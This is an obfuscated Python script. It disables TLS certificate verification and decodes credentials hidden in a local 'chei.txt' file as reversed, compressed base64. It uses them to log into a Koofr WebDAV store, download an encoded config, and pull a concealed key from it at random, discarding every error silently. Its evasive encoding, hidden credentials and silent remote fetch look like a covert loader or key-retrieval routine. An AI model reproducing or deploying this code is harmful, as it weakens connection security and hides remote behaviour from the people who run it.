_A='chei.txt'
import urllib.request,base64,zlib,re,os,random,ssl
if hasattr(ssl,'_create_unverified_context'):ssl._create_default_https_context=ssl._create_unverified_context
def _iI1(t):
	if not t or len(t)<5:return
	B=re.search('[!@#$%&*]',t)
	if B:
		try:
			A=t[:B.start()][::-1]
			while len(A)%4!=0:A+='='
			return zlib.decompress(base64.b64decode(A)).decode('utf-8')
		except:return
def get_auth_pieces():
	C=None;A=_iI1
	try:
		D=os.path.join(os.path.dirname(os.path.abspath(__file__)),_A)
		if not os.path.exists(D):return
		with open(D,'r')as E:B=E.read().splitlines()
		F=A(B[2]);G=A(B[4]);H=A(B[6]);return F,G,H
	except:return C,C,C
def get_cloud_key():
	B='.';A=_iI1
	try:
		O='https://app.koofr.net/dav/Koofr/logare/koofr_config.txt';G=os.path.join(os.path.dirname(os.path.abspath(__file__)),_A)
		if not os.path.exists(G):return
		with open(G,'r')as P:C=P.read().splitlines()
		H,I,J=A(C[2]),A(C[4]),A(C[6])
		if not all([H,I,J]):return
		Q='{}.com'.format(H.split(B)[0]+'@'+I.split(B)[0]);R=base64.b64encode('{}:{}'.format(Q,J.split(B)[0]).encode()).decode();K=urllib.request.Request(O);K.add_header('Authorization','Basic '+R)
		with urllib.request.urlopen(K,timeout=15)as S:
			D=S.read().decode('utf-8').splitlines();L,M=A(D[8]),A(D[10])
			if L and M:
				T,E=L[:2]+M[:2],[]
				for U in D:
					F=A(U)
					if F and'.{}'.format(T)in F:
						N=F.split(B)[0]
						if len(N)>15:E.append(N)
				if E:return random.choice(E)
	except:0